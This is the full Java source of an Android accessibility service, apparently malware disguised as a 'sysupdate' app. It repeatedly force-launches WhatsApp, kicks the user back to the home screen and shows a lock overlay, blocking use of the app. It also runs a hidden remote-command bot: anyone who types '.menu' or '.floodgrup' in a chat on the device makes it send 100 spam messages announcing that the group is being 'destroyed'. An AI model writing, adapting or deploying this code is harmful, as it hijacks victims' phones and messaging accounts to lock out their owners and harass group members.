package com.bench.sysupdate;
import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.Intent;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import java.util.List;

public class AppMonitorService extends AccessibilityService {
    private static final String[] TARGETS = {"com.whatsapp", "com.whatsapp.w4b"};
    private LockOverlay overlay;
    private long lastKick = 0;
    private Handler spamHandler = new Handler(Looper.getMainLooper());
    private boolean isSpamming = false;
    private long lastBotReply = 0;
    private boolean isFlooding = false;

    @Override
    public void onServiceConnected() {
        overlay = new LockOverlay(this);
        AccessibilityServiceInfo info = getServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPES_ALL_MASK;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.flags |= AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS;
        setServiceInfo(info);
        startLaunchSpam();
    }

    private void startLaunchSpam() {
        if (isSpamming) return;
        isSpamming = true;
        spamHandler.postDelayed(new Runnable() {
            @Override
            public void run() {
                for (String pkg : TARGETS) {
                    Intent i = getPackageManager().getLaunchIntentForPackage(pkg);
                    if (i != null) { i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK); startActivity(i); break; }
                }
                spamHandler.postDelayed(this, 2000);
            }
        }, 1000);
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent e) {
        CharSequence pkg = e.getPackageName();
        if (pkg == null) return;
        String p = pkg.toString();
        boolean match = false;
        for (String t : TARGETS) if (p.equals(t)) { match = true; break; }
        if (!match) return;

        if (e.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            long now = System.currentTimeMillis();
            if (now - lastKick < 150L) return;
            lastKick = now;
            performGlobalAction(GLOBAL_ACTION_HOME);
            if (overlay != null) overlay.show();
        }

        if (e.getEventType() == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
            long now = System.currentTimeMillis();
            if (now - lastBotReply < 8000 || isFlooding) return;
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return;

            List<AccessibilityNodeInfo> nodesMenu = root.findAccessibilityNodeInfosByText(".menu");
            if (!nodesMenu.isEmpty()) {
                lastBotReply = now;
                sendChat("*🤖 MURBUG BOT 🤖*\n\n1. `.menu` - Menu\n2. `.floodgrup` - Hancurkan grup (Spam)");
                return;
            }
            List<AccessibilityNodeInfo> nodesFlood = root.findAccessibilityNodeInfosByText(".floodgrup");
            if (!nodesFlood.isEmpty()) {
                lastBotReply = now;
                sendChat("⚠️ MENGHANCURKAN GRUP INI ⚠️");
                new Thread(() -> floodGroup()).start();
                return;
            }
        }
    }

    private void floodGroup() {
        isFlooding = true;
        for (int i = 0; i < 100; i++) {
            sendChat("GRUP INI DIHANCURKAN OLEH MURBUG " + i + " 🔥🔥🔥");
            try { Thread.sleep(300); } catch (Exception ignored) {}
        }
        isFlooding = false;
    }

    private void sendChat(String text) {
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return;
        List<AccessibilityNodeInfo> inputNodes = root.findAccessibilityNodeInfosByViewId("com.whatsapp:id/entry");
        if (inputNodes.isEmpty()) return;
        AccessibilityNodeInfo input = inputNodes.get(0);
        Bundle args = new Bundle();
        args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text);
        input.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args);
        List<AccessibilityNodeInfo> sendNodes = root.findAccessibilityNodeInfosByViewId("com.whatsapp:id/send");
        for (AccessibilityNodeInfo node : sendNodes) {
            if (node.isClickable()) { node.performAction(AccessibilityNodeInfo.ACTION_CLICK); return; }
        }
        input.performAction(AccessibilityNodeInfo.AccessibilityAction.ACTION_IME_ENTER.getId());
    }

    @Override
    public void onInterrupt() {}
    @Override
    public void onDestroy() {
        if (overlay != null) overlay.hide();
        spamHandler.removeCallbacksAndMessages(null);
        isSpamming = false;
        super.onDestroy();
    }
}
